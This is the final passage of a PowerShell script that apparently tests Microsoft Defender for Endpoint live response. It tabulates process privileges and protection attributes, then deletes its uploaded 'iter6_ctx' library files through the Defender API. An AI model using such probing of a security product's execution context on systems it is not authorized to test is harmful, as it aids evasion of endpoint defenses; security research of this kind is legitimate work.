    $out += "  $($m.PadRight(6)) | $($r.Status.PadRight(6)) | $($ppl.PadRight(3)) | $($parent.PadRight(6)) | $($sd.PadRight(7)) | $($qlim.PadRight(10)) | $($vmrd.PadRight(10)) | $($all.PadRight(9)) | $privs"
}

# ========================================================================
#  PHASE 5: CLEANUP
# ========================================================================
Write-Host "`n[PHASE 5] Cleanup..." -ForegroundColor Yellow
foreach ($name in @("iter6_ctx_noparam.ps1", "iter6_ctx_param.ps1")) {
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$name" `
            -Headers $authH -Method DELETE -ErrorAction SilentlyContinue
        $out += "  Deleted $name"
    } catch {}
}

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
$duration = [math]::Round(((Get-Date) - [DateTime]::ParseExact($startTs, "yyyy-MM-dd HH:mm:ss", $null)).TotalMinutes, 1)
$out += ""
$out += "================================================================"
$out += "  ITERATION 6 COMPLETE"
$out += "  Duration: $duration minutes"
$out += "================================================================"

$out -join "`n" | Out-File -FilePath $outFile -Encoding UTF8
Write-Host "`n[DONE] Results: $outFile" -ForegroundColor Green
Write-Host "Duration: $duration min" -ForegroundColor Cyan
